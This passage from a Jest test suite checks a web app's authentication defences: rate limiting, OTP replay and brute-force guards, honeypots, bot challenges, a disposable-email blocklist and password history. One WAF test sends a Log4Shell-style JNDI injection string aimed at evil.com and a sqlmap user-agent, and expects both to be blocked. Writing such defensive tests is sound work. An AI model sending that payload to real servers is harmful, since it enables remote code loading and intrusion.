  // =========================================================================
  describe('11. Advanced Security & Attack Prevention', () => {
    it('strictly enforces password case-sensitivity during login (rejects lowercase variations)', async () => {
      // testUserA has password 'Password123!' with uppercase 'P'
      const lowercaseAttempt = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserA.username,
          password: 'password123!', // lowercase 'p'
        });

      expect([401, 400]).toContain(lowercaseAttempt.status);
      expect(lowercaseAttempt.body.success).toBe(false);

      // Correct case succeeds
      const correctAttempt = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserA.username,
          password: 'Password123!',
        });

      expect(correctAttempt.status).toBe(200);
      expect(correctAttempt.body.success).toBe(true);
    });

    it('enforces IP-based rate limiting on repeated failed logins (HTTP 429) without locking legitimate user out', async () => {
      const prevTrustProxy = process.env.TRUST_PROXY;
      process.env.TRUST_PROXY = 'true';
      try {
        const victimUser = `bf_user_${Date.now()}`;
        const victimEmail = `${victimUser}@example.com`;
        const legitUser = `bf_legit_${Date.now()}`;
        const legitEmail = `${legitUser}@example.com`;
        const attackerIp = '198.51.100.42';
        const legitimateIp = '203.0.113.88';

        // Register victim user & a separate legitimate user to test IP isolation
        const reg = await request(server)
          .post('/api/auth/register-init')
          .send({
            username: victimUser,
            email: victimEmail,
            password: 'CorrectPass999!',
            name: 'Brute Force Victim',
          });
        expect([200, 201]).toContain(reg.status);

        const regLegit = await request(server)
          .post('/api/auth/register-init')
          .send({
            username: legitUser,
            email: legitEmail,
            password: 'CorrectPass999!',
            name: 'Legit Separate User',
          });
        expect([200, 201]).toContain(regLegit.status);

        // Attacker attempts 5 wrong passwords consecutively from their IP
        for (let i = 0; i < 5; i++) {
          const failRes = await request(server)
            .post('/api/auth/login')
            .set('X-Forwarded-For', attackerIp)
            .send({
              identifier: victimUser,
              password: `WrongPassword_${i}`,
            });
          expect([401, 429]).toContain(failRes.status);
        }

        // 6th attempt from the attacker's IP is throttled with HTTP 429
        const lockedAttempt = await request(server)
          .post('/api/auth/login')
          .set('X-Forwarded-For', attackerIp)
          .send({
            identifier: victimUser,
            password: 'WrongPassword_6',
          });

        expect(lockedAttempt.status).toBe(429);
        expect(lockedAttempt.body.locked).toBe(true);

        // A legitimate user on another IP is NOT locked out by the attacker's IP ban and logs in cleanly
        const ownerAttempt = await request(server)
          .post('/api/auth/login')
          .set('X-Forwarded-For', legitimateIp)
          .send({
            identifier: legitUser,
            password: 'CorrectPass999!',
          });

        expect(ownerAttempt.status).toBe(200);
        expect(ownerAttempt.body.success).toBe(true);
        expect(ownerAttempt.body.user?.username).toBe(legitUser);

        // Reset test rate limits
        await request(server).post('/api/test/reset');
      } finally {
        if (prevTrustProxy === undefined) delete process.env.TRUST_PROXY;
        else process.env.TRUST_PROXY = prevTrustProxy;
      }
    });

    it('invalidates existing session tokens when user changes password (Token Revocation)', async () => {
      const uRevoke = `tok_rev_${Date.now()}`;
      const eRevoke = `${uRevoke}@example.com`;
      const passOriginal = 'OriginalPass123!';
      const passNew = 'NewlyUpdatedPass456!';

      // Register user and get initial session token
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uRevoke,
          email: eRevoke,
          password: passOriginal,
          name: 'Session Revocation User',
        });
      expect([200, 201]).toContain(reg.status);
      const userObj = reg.body.user;
      const originalToken = reg.body.token || `tok_${userObj.id}_${Date.now() - 5000}`;

      // Verify token is valid initially
      const check1 = await request(server)
        .post('/api/auth/validate-session')
        .set('Authorization', `Bearer ${originalToken}`)
        .send({ token: originalToken });

      expect(check1.status).toBe(200);
      expect(check1.body.valid).toBe(true);

      // Change password
      const changeRes = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: userObj.id,
          username: uRevoke,
          email: eRevoke,
          oldPassword: passOriginal,
          newPassword: passNew,
          confirmPassword: passNew,
        });

      expect(changeRes.status).toBe(200);
      expect(changeRes.body.success).toBe(true);

      // Original token must now be REVOKED (HTTP 401)
      const check2 = await request(server)
        .post('/api/auth/validate-session')
        .set('Authorization', `Bearer ${originalToken}`)
        .send({ token: originalToken });

      expect(check2.status).toBe(401);
      expect(check2.body.sessionRevoked).toBe(true);

      // Verify old password fails login (401) and new password logs in successfully (200)
      const failRevokeOldLog = await request(server).post('/api/auth/login').send({
        identifier: uRevoke,
        password: passOriginal,
      });
      expect(failRevokeOldLog.status).toBe(401);

      const succRevokeNewLog = await request(server).post('/api/auth/login').send({
        identifier: uRevoke,
        password: passNew,
      });
      expect(succRevokeNewLog.status).toBe(200);
      expect(succRevokeNewLog.body.token).toBeTruthy();
    });

    it('prevents OTP replay attack (already used OTP cannot be reused)', async () => {
      const uReplay = `replay_${Date.now()}`;
      const eReplay = `${uReplay}@example.com`;

      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uReplay,
          email: eReplay,
          password: 'SafePass123!',
          name: 'Replay User',
        });
      const userId = reg.body.user?.id;

      // Request OTP
      await request(server).post('/api/test/reset');
      const sendRes = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: eReplay, userId });
      const otpCode = await fetchTestOtp(eReplay, sendRes.body?.code);
      expect(otpCode).toBeTruthy();

      // First use: succeeds
      const firstUse = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: eReplay, userId, otp: otpCode });
      expect(firstUse.status).toBe(200);
      expect(firstUse.body.success).toBe(true);

      // Second use of the exact same OTP (Replay attack): MUST FAIL
      const secondUse = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: eReplay, userId, otp: otpCode });
      expect([400, 404]).toContain(secondUse.status);
      expect(secondUse.body.success).toBe(false);
    });

    it('invalidates pending OTP after 5 consecutive incorrect attempts (Brute-Force Guard)', async () => {
      const uBrute = `otp_bf_${Date.now()}`;
      const eBrute = `${uBrute}@example.com`;

      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uBrute,
          email: eBrute,
          password: 'SafePass123!',
          name: 'OTP Brute Force User',
        });
      const userId = reg.body.user?.id;

      // Request OTP
      await request(server).post('/api/test/reset');
      const sendRes = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: eBrute, userId });
      const correctOtp = await fetchTestOtp(eBrute, sendRes.body?.code);
      expect(correctOtp).toBeTruthy();

      // Send 5 incorrect OTP attempts
      for (let i = 0; i < 5; i++) {
        const fail = await request(server)
          .post('/api/auth/confirm-verify-email-otp')
          .send({ email: eBrute, userId, otp: '000000' });
        expect(fail.status).toBe(400);
      }

      // Now even sending the CORRECT OTP must be rejected because code is exhausted!
      const finalAttempt = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: eBrute, userId, otp: correctOtp });
      expect(finalAttempt.status).toBe(400);
      expect(finalAttempt.body.success).toBe(false);
    });

    it('rejects changing email to a canonical alias of the user current email (Self-Change Rejection)', async () => {
      const uCanon = `canon_self_${Date.now()}`;
      const eCanon = `self.fairshare.${Date.now()}@gmail.com`;

      // Register and verify
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uCanon,
          email: eCanon,
          password: 'SafePass123!',
          name: 'Canon Self User',
        });
      const userId = reg.body.user?.id;

      // Try changing to a plus-alias or dot-alias of the same inbox
      const aliasEmail = eCanon.replace('@gmail.com', '+work@gmail.com');
      const aliasChange = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId,
          currentEmail: eCanon,
          newEmail: aliasEmail,
        });

      expect([400, 409]).toContain(aliasChange.status);
      expect(aliasChange.body.success).toBe(false);
    });
  });

  // =========================================================================
  // 12. In-App Randomized Anti-Bot Challenge ("أنا لست روبوتًا")
  // =========================================================================
  describe('12. In-App Randomized Anti-Bot Challenge', () => {
    it('generates a randomized mathematical security challenge via /api/auth/bot-challenge', async () => {
      const res = await request(server).get('/api/auth/bot-challenge');
      expect(res.status).toBe(200);
      expect(res.body.success).toBe(true);
      expect(res.body.challengeId).toBeTruthy();
      expect(res.body.question).toBeTruthy();
      expect(res.body.prompt).toBeTruthy();
    });

    it('rejects incorrect answers to the anti-bot challenge', async () => {
      const chRes = await request(server).get('/api/auth/bot-challenge');
      const chId = chRes.body.challengeId;

      const wrongRes = await request(server)
        .post('/api/auth/verify-bot-challenge')
        .send({ challengeId: chId, answer: 99999 });

      expect(wrongRes.status).toBe(400);
      expect(wrongRes.body.success).toBe(false);
    });

    it('verifies correct answer, returns single-use token, and blocks replay', async () => {
      const chRes = await request(server).get('/api/auth/bot-challenge');
      const chId = chRes.body.challengeId;
      const prompt = chRes.body.prompt; // e.g. "5 + 7"
      const [n1, n2] = prompt.split('+').map((s: string) => Number(s.trim()));
      const expectedAnswer = n1 + n2;

      // Verify correct answer
      const correctRes = await request(server)
        .post('/api/auth/verify-bot-challenge')
        .send({ challengeId: chId, answer: expectedAnswer });

      expect(correctRes.status).toBe(200);
      expect(correctRes.body.success).toBe(true);
      expect(correctRes.body.verified).toBe(true);
      expect(correctRes.body.token).toBeTruthy();

      // Replay check: cannot solve the same challenge twice
      const replayRes = await request(server)
        .post('/api/auth/verify-bot-challenge')
        .send({ challengeId: chId, answer: expectedAnswer });

      expect(replayRes.status).toBe(400);
      expect(replayRes.body.success).toBe(false);
    });
  });

  // =========================================================================
  // 13. WAF & Unauthorized Bot Privilege Stripping Tests
  // =========================================================================
  describe('13. WAF & Unauthorized Bot Privilege Stripping Security Tests', () => {
    it('blocks malicious scanner user-agents via WAF (HTTP 403)', async () => {
      const res = await request(server)
        .get('/api/ping')
        .set('User-Agent', 'sqlmap/1.5.2#stable');
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.error).toContain('WAF');
    });

    it('blocks exploit injection payloads in request URL (HTTP 403)', async () => {
      const res = await request(server)
        .get('/api/ping?test=${jndi:ldap://evil.com}');
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.error).toContain('WAF');
    });

    it('strictly rejects unauthorized bot registration (HTTP 403)', async () => {
      const res = await request(server)
        .post('/api/auth/register-init')
        .set('User-Agent', 'UnauthorizedAutomatedBot/1.0')
        .send({
          username: `unauth_reg_${timestamp}`,
          email: `unauth_reg_${timestamp}@example.com`,
          password: 'Password123!',
          name: 'Unauthorized Bot',
        });
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly rejects unauthorized bot account list creation (HTTP 403)', async () => {
      const res = await request(server)
        .post('/api/sync/accounts')
        .set('User-Agent', 'UnauthorizedAutomatedBot/1.0')
        .send({
          userId: testUserA.id || `owner_unauth_${timestamp}`,
          accounts: [
            {
              id: `acc_sub_${timestamp}`,
              username: `unauth_sub_${timestamp}`,
              email: `unauth_sub_${timestamp}@example.com`,
              password: 'Password123!',
              name: 'Unauthorized Sub Account',
              mode: 'ONLINE',
            },
          ],
        });
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly rejects unauthorized bot login (HTTP 403)', async () => {
      const res = await request(server)
        .post('/api/auth/login')
        .set('User-Agent', 'UnauthorizedAutomatedBot/1.0')
        .send({
          identifier: testUserA.username,
          password: testUserA.password,
        });
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly rejects unauthorized bot password change (HTTP 403)', async () => {
      const res = await request(server)
        .post('/api/auth/change-password')
        .set('User-Agent', 'UnauthorizedAutomatedBot/1.0')
        .send({
          userId: testUserA.id,
          username: testUserA.username,
          oldPassword: testUserA.password,
          newPassword: 'NewPassword123!',
          confirmPassword: 'NewPassword123!',
        });
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly rejects unauthorized bot email change (HTTP 403)', async () => {
      const res = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('User-Agent', 'UnauthorizedAutomatedBot/1.0')
        .send({
          userId: testUserA.id,
          newEmail: `new_hacked_${timestamp}@example.com`,
        });
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.isBot).toBe(true);
    });
  });

  // =========================================================================
  // 14. Advanced Registration & Verification Security Controls
  // =========================================================================
  describe('14. Advanced Registration & Verification Security Controls', () => {
    // 1. Honeypot Trap
    it('strictly triggers Honeypot Trap and returns HTTP 403 when fax_number is filled', async () => {
      const res = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `honey_${timestamp}`,
          email: `honey_${timestamp}@example.com`,
          password: 'Password123!',
          name: 'Honeypot User',
          fax_number: '+1-555-0199', // Bot filled invisible honeypot!
        });
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.isBot).toBe(true);
      expect(res.body.error).toContain('التحقق البشري');
      expect(res.body.error).not.toContain('Honeypot');
    });

    it('strictly triggers Honeypot Trap and returns HTTP 403 during login when fax_number is filled', async () => {
      const res = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: testUserA.username,
          password: testUserA.password,
          fax_number: 'automated_spam_bot_fax',
        });
      expect(res.status).toBe(403);
      expect(res.body.success).toBe(false);
      expect(res.body.isBot).toBe(true);
    });

    // 2. CAPTCHA Expiration & Single-Use
    it('strictly rejects reuse of verified bot token (Single Use / Replay Attack Prevention)', async () => {
      const chRes = await request(server).get('/api/auth/bot-challenge');
      const chId = chRes.body.challengeId;
      const [n1, n2] = chRes.body.prompt.split('+').map((s: string) => Number(s.trim()));
      const expectedAnswer = n1 + n2;

      // Solve challenge to get a genuine single-use verified token
      const verRes = await request(server)
        .post('/api/auth/verify-bot-challenge')
        .send({ challengeId: chId, answer: expectedAnswer });
      expect(verRes.status).toBe(200);
      const verifiedToken = verRes.body.token;
      expect(verifiedToken).toBeTruthy();

      // First use with simulated bot check: passes with valid token
      const uFirst = `first_tok_${Date.now()}`;
      const reg1 = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uFirst,
          email: `${uFirst}@example.com`,
          password: 'Password123!',
          name: 'First Token User',
          botToken: verifiedToken,
        });
      expect([200, 201]).toContain(reg1.status);
      expect(reg1.body.success).toBe(true);

      // Second use of the EXACT same token (Replay Attack): MUST be rejected with HTTP 403!
      const uSecond = `second_tok_${Date.now()}`;
      const reg2 = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uSecond,
          email: `${uSecond}@example.com`,
          password: 'Password123!',
          name: 'Second Token User',
          botToken: verifiedToken, // Reused token!
        });
      expect(reg2.status).toBe(403);
      expect(reg2.body.success).toBe(false);
      expect(reg2.body.isBot).toBe(true);
    });

    it('strictly rejects bot token when expired (> 3 minutes)', async () => {
      const chRes = await request(server).get('/api/auth/bot-challenge');
      const chId = chRes.body.challengeId;
      const [n1, n2] = chRes.body.prompt.split('+').map((s: string) => Number(s.trim()));
      const expectedAnswer = n1 + n2;

      const verRes = await request(server)
        .post('/api/auth/verify-bot-challenge')
        .send({ challengeId: chId, answer: expectedAnswer });
      const verifiedToken = verRes.body.token;

      // Expire the token via test helper
      await request(server)
        .post('/api/test/expire-bot-token')
        .send({ token: verifiedToken });

      // Attempt to register with expired token
      const uExp = `exp_tok_${Date.now()}`;
      const regExp = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uExp,
          email: `${uExp}@example.com`,
          password: 'Password123!',
          name: 'Expired Token User',
          botToken: verifiedToken,
        });
      expect(regExp.status).toBe(403);
      expect(regExp.body.success).toBe(false);
    });

    // 3. Disposable Email Blocklist
    it('strictly rejects registration with disposable email domains (tempmail, yopmail, mailinator)', async () => {
      const disposableEmails = [
        `bot_${Date.now()}@tempmail.com`,
        `bot_${Date.now()}@yopmail.com`,
        `bot_${Date.now()}@mailinator.com`,
        `bot_${Date.now()}@10minutemail.com`,
        `bot_${Date.now()}@guerrillamail.com`,
        `bot_${Date.now()}@fakeinbox.com`,
      ];

      for (const email of disposableEmails) {
        const u = `disp_${Math.random().toString(36).slice(2, 8)}`;
        const res = await request(server)
          .post('/api/auth/register-init')
          .send({
            username: u,
            email,
            password: 'Password123!',
            name: 'Disposable User',
          });
        expect(res.status).toBe(400);
        expect(res.body.success).toBe(false);
        expect(res.body.error).toMatch(/مؤقت/);
      }
    });

    it('accepts registration with legitimate personal, educational, and institutional domains', async () => {
      const legitimateEmails = [
        `valid_${Date.now()}@gmail.com`,
        `valid_${Date.now()}@outlook.com`,
        `valid_${Date.now()}@yahoo.com`,
        `valid_${Date.now()}@university.edu`,
        `valid_${Date.now()}@company.org`,
      ];

      for (const email of legitimateEmails) {
        const u = `legit_${Math.random().toString(36).slice(2, 8)}`;
        const res = await request(server)
          .post('/api/auth/register-init')
          .send({
            username: u,
            email,
            password: 'Password123!',
            name: 'Legit User',
          });
        expect([200, 201]).toContain(res.status);
        expect(res.body.success).toBe(true);
      }
    });

    // 4. Auto-Purge & Client Cleanup (7-day unverified lifecycle simulation)
    it('backdates unverified user by 8 days, purges them from database, and returns accountDeleted on validate-session', async () => {
      const uPurge = `purge_test_${Date.now()}`;
      const ePurge = `${uPurge}@gmail.com`;

      // 1. Create an unverified user
      const regRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uPurge,
          email: ePurge,
          password: 'Password123!',
          name: 'Purge Candidate',
        });
      expect([200, 201]).toContain(regRes.status);
      const userId = regRes.body.user?.id;
      const sessionToken = regRes.body.token;
      expect(userId).toBeTruthy();
      expect(sessionToken).toBeTruthy();

      // 2. Validate session while fresh (within 7 days): MUST be valid
      const freshCheck = await request(server)
        .post('/api/auth/validate-session')
        .set('Authorization', `Bearer ${sessionToken}`)
        .send({ token: sessionToken });
      expect(freshCheck.status).toBe(200);
      expect(freshCheck.body.valid).toBe(true);

      // 3. Backdate the unverified account by 8 days (past the 7-day grace period)
      const backdateRes = await request(server)
        .post('/api/test/backdate-user')
        .send({ userId, daysAgo: 8 });
      expect(backdateRes.status).toBe(200);
      expect(backdateRes.body.success).toBe(true);

      // 4. Validate session now: MUST detect the 7-day expiration, purge user, and return accountDeleted: true
      const expiredCheck = await request(server)
        .post('/api/auth/validate-session')
        .set('Authorization', `Bearer ${sessionToken}`)
        .send({ token: sessionToken });
      expect(expiredCheck.status).toBe(401);
      expect(expiredCheck.body.success).toBe(false);
      expect(expiredCheck.body.accountDeleted).toBe(true);
      expect(expiredCheck.body.sessionRevoked).toBe(true);

      // 5. Verify the purged user is completely deleted and their username & email are immediately available for new registration
      const reRegRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uPurge,
          email: ePurge,
          password: 'NewPassword123!',
          name: 'Reborn User',
        });
      expect([200, 201]).toContain(reRegRes.status);
      expect(reRegRes.body.success).toBe(true);
    });
  });

  // =========================================================================
  // 15. Security Hardening & Bot Tests (Technical Requirements)
  // =========================================================================
  describe('15. Security Hardening & Bot Tests (Technical Requirements)', () => {
    // 1. Universal Honeypot on ALL endpoints
    it('strictly triggers Honeypot Trap on batch accounts (/api/sync/accounts) and returns HTTP 403 isBot:true', async () => {
      const res = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: 'usr_mock',
          accounts: [],
          fax_number: '1234567890',
        });
      expect(res.status).toBe(403);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly triggers Honeypot Trap on direct password change and returns HTTP 403 isBot:true', async () => {
      const res = await request(server)
        .post('/api/auth/change-password')
        .send({
          oldPassword: 'OldPassword123!',
          newPassword: 'NewPassword123!',
          confirmPassword: 'NewPassword123!',
          fax_number: '1234567890',
        });
      expect(res.status).toBe(403);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly triggers Honeypot Trap on send-reset-otp and returns HTTP 403 isBot:true', async () => {
      const res = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({
          email: 'user@example.com',
          fax_number: '1234567890',
        });
      expect(res.status).toBe(403);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly triggers Honeypot Trap on reset-password-with-otp and returns HTTP 403 isBot:true', async () => {
      const res = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .send({
          email: 'user@example.com',
          otp: '123456',
          newPassword: 'NewPassword123!',
          confirmPassword: 'NewPassword123!',
          fax_number: '1234567890',
        });
      expect(res.status).toBe(403);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly triggers Honeypot Trap on send-email-change-otp and returns HTTP 403 isBot:true', async () => {
      const res = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: 'usr_mock',
          newEmail: 'new@example.com',
          fax_number: '1234567890',
        });
      expect(res.status).toBe(403);
      expect(res.body.isBot).toBe(true);
    });

    it('strictly triggers Honeypot Trap on verify-email-change and returns HTTP 403 isBot:true', async () => {
      const res = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: 'usr_mock',
          otp: '123456',
          fax_number: '1234567890',
        });
      expect(res.status).toBe(403);
      expect(res.body.isBot).toBe(true);
    });

    // 2. Disposable Email Rejection across Batch Accounts and Email Change
    it('strictly rejects disposable emails in batch accounts list creation', async () => {
      const res = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: 'usr_owner_batch',
          accounts: [
            {
              id: `acc_sub_disp_${Date.now()}`,
              name: 'Disposable Sub',
              username: `subdisp_${Date.now()}`,
              email: 'baduser@mailinator.com',
            },
          ],
        });
      expect(res.status).toBe(400);
      expect(res.body.success).toBe(false);
      expect(res.body.error).toMatch(/مؤقت/);
    });

    it('strictly rejects disposable emails when requesting email change', async () => {
      const res = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: testUserA.id,
          currentEmail: testUserA.email,
          newEmail: 'trash@tempmail.com',
          currentPassword: testUserA.password,
        });
      expect(res.status).toBe(400);
      expect(res.body.success).toBe(false);
      expect(res.body.error).toMatch(/مؤقت/);
    });

    // 3. Password Strength (Entropy & Dictionary) and Password History
    it('rejects passwords that are common dictionary words or have low entropy', async () => {
      const weakPasswords = ['password', '12345678', 'qwerty123', 'admin123'];
      for (const weakPass of weakPasswords) {
        const u = `weak_${Math.random().toString(36).slice(2, 7)}`;
        const res = await request(server)
          .post('/api/auth/register-init')
          .send({
            username: u,
            email: `${u}@gmail.com`,
            password: weakPass,
            name: 'Weak Pass User',
          });
        expect(res.status).toBe(400);
        expect(res.body.success).toBe(false);
      }
    });

    it('rejects weak passwords in batch accounts list creation, direct change, and OTP reset', async () => {
      // 1. Weak password in accounts list creation enforced by default
      const resSync = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: 'usr_owner_pwd',
          accounts: [
            {
              id: `acc_weak_${Date.now()}`,
              name: 'Weak Sub',
              username: `subweak_${Date.now()}`,
              email: `subweak_${Date.now()}@gmail.com`,
              password: '123',
            },
          ],
        });
      expect(resSync.status).toBe(400);
      expect(resSync.body.success).toBe(false);

      // 2. Weak password in direct password change
      const resChg = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: testUserA.id,
          oldPassword: testUserA.password,
          newPassword: 'short',
          confirmPassword: 'short',
          username: testUserA.username,
        });
      expect(resChg.status).toBe(400);
      expect(resChg.body.success).toBe(false);

      // 3. Weak password in OTP password reset
      const resReset = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .send({
          userId: testUserA.id,
          email: testUserA.email,
          otp: '123456',
          newPassword: 'short',
          confirmPassword: 'short',
        });
      expect(resReset.status).toBe(400);
      expect(resReset.body.success).toBe(false);
    });

    it('ensures cross-account password history independence: Account 2 can use Account 1 past password', async () => {
      const uAcc1 = `indep1_${Date.now()}`;
      const eAcc1 = `${uAcc1}@fairshare-test.org`;
      const uAcc2 = `indep2_${Date.now()}`;
      const eAcc2 = `${uAcc2}@fairshare-test.org`;
      const sharedPassword = 'F@irSh@re#2026!Str0ng';
      const secondPassword = 'Sec0nd!Hist#P@ss456';

      // Register Account 1 with sharedPassword
      const reg1 = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uAcc1, email: eAcc1, password: sharedPassword, name: 'Account 1' });
      expect([200, 201]).toContain(reg1.status);
      const acc1Id = reg1.body.user.id;

      // Change Account 1 to secondPassword
      const ch1 = await request(server)
        .post('/api/auth/change-password')
        .send({ userId: acc1Id, oldPassword: sharedPassword, newPassword: secondPassword, confirmPassword: secondPassword });
      expect(ch1.status).toBe(200);

      // Account 1 cannot reuse sharedPassword
      const reuse1 = await request(server)
        .post('/api/auth/change-password')
        .send({ userId: acc1Id, oldPassword: secondPassword, newPassword: sharedPassword, confirmPassword: sharedPassword });
      expect(reuse1.status).toBe(400);

      // Register Account 2 with sharedPassword -> MUST SUCCEED (Isolation between accounts)
      const reg2 = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uAcc2, email: eAcc2, password: sharedPassword, name: 'Account 2' });
      expect([200, 201]).toContain(reg2.status);
      expect(reg2.body.success).toBe(true);
    });

    it('guarantees notification recipient isolation and prevents duplicate or misdirected emails during email change', async () => {
      const uNotif = `notif_${Date.now()}`;
      const eOld = `${uNotif}.old@fairshare-test.org`;
      const eNew = `${uNotif}.new@fairshare-test.org`;

      // 1. Create unverified account
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uNotif, email: eOld, password: 'F@irSh@re#2026!Str0ng', name: 'Notif Tester' });
      expect([200, 201]).toContain(reg.status);
      const notifUserId = reg.body.user.id;

      // Unverified account changing email -> recipient is ONLY new email (isOldEmail: false)
      const unvChange = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({ userId: notifUserId, currentEmail: eOld, newEmail: eNew, isUnverified: true });
      expect(unvChange.status).toBe(200);
      expect(unvChange.body.recipientEmail).toBe(eNew);
      expect(unvChange.body.isOldEmail).toBe(false);

      // Verify the new email with the retrieved OTP code
      const otpCode = unvChange.body.code || (await fetchTestOtp(eNew));
      const verifyChange = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: notifUserId, otp: otpCode, currentEmail: eOld, newEmail: eNew });
      expect(verifyChange.status).toBe(200);
      expect(verifyChange.body.retiredOldEmail).toBe(eOld);

      // Subsequent notifications (e.g. password reset) go ONLY to the new email
      await request(server).post('/api/test/reset');
      const resetReq = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ userId: notifUserId, email: eNew });
      expect(resetReq.status).toBe(200);
      expect(resetReq.body.email).toBe(eNew);
    });

    it('strictly prevents reusing the last 3 passwords for the same account (Password History Guard across Change-Password and Reset-Password with old/new login tests)', async () => {
      // -------------------------------------------------------------------------
      // PART A: Password History & 4-Cycle Rotation via Old Password (/api/auth/change-password)
      // -------------------------------------------------------------------------
      const uHist = `hist_${Date.now()}`;
      const eHist = `${uHist}@gmail.com`;
      const pass1 = 'InitialPassword123!';
      const pass2 = 'SecondPassword456!';
      const pass3 = 'ThirdPassword789!';
      const pass4 = 'FourthPassword101!';

      // 1. Register with pass1 & verify initial login
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uHist, email: eHist, password: pass1, name: 'History User' });
      expect([200, 201]).toContain(reg.status);
      const userId = reg.body.user.id;

      const loginInit = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass1 });
      expect(loginInit.status).toBe(200);

      // 2. Change to pass2
      const ch1 = await request(server)
        .post('/api/auth/change-password')
        .send({ userId, oldPassword: pass1, newPassword: pass2, confirmPassword: pass2 });
      expect(ch1.status).toBe(200);

      // 2a. Verify login with old pass1 FAILS (HTTP 401)
      const loginFailPass1 = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass1 });
      expect(loginFailPass1.status).toBe(401);

      // 2b. Verify login with new pass2 SUCCEEDS (HTTP 200)
      const loginSuccessPass2 = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass2 });
      expect(loginSuccessPass2.status).toBe(200);

      // 2c. Attempt to revert to pass1 (in last 3) -> MUST FAIL (HTTP 400)
      const reuse1 = await request(server)
        .post('/api/auth/change-password')
        .send({ userId, oldPassword: pass2, newPassword: pass1, confirmPassword: pass1 });
      expect(reuse1.status).toBe(400);
      expect(reuse1.body.success).toBe(false);
      expect(reuse1.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // 3. Change to pass3
      const ch2 = await request(server)
        .post('/api/auth/change-password')
        .send({ userId, oldPassword: pass2, newPassword: pass3, confirmPassword: pass3 });
      expect(ch2.status).toBe(200);

      // 3a. Old pass2 rejected on login (401), new pass3 accepted (200)
      const loginFailPass2 = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass2 });
      expect(loginFailPass2.status).toBe(401);
      const loginSuccessPass3 = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass3 });
      expect(loginSuccessPass3.status).toBe(200);

      // 3b. Attempt to revert to pass2 (in last 3) -> MUST FAIL (HTTP 400)
      const reuse2 = await request(server)
        .post('/api/auth/change-password')
        .send({ userId, oldPassword: pass3, newPassword: pass2, confirmPassword: pass2 });
      expect(reuse2.status).toBe(400);
      expect(reuse2.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // 4. Change to pass4 (now history holds [pass2, pass3, pass4]; pass1 fell out of last 3)
      const ch3 = await request(server)
        .post('/api/auth/change-password')
        .send({ userId, oldPassword: pass3, newPassword: pass4, confirmPassword: pass4 });
      expect(ch3.status).toBe(200);

      // 4a. Old pass3 rejected on login (401), new pass4 accepted (200)
      const loginFailPass3 = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass3 });
      expect(loginFailPass3.status).toBe(401);
      const loginSuccessPass4 = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass4 });
      expect(loginSuccessPass4.status).toBe(200);

      // 5. Pass1 is now beyond the last 3 passwords -> 4th cycle can reuse pass1 successfully!
      const reusePass1AfterCycle = await request(server)
        .post('/api/auth/change-password')
        .set('x-bypass-cooldown', 'true')
        .send({ userId, oldPassword: pass4, newPassword: pass1, confirmPassword: pass1 });
      expect(reusePass1AfterCycle.status).toBe(200);
      expect(reusePass1AfterCycle.body.success).toBe(true);

      // 5a. Login with old pass4 FAILS (HTTP 401)
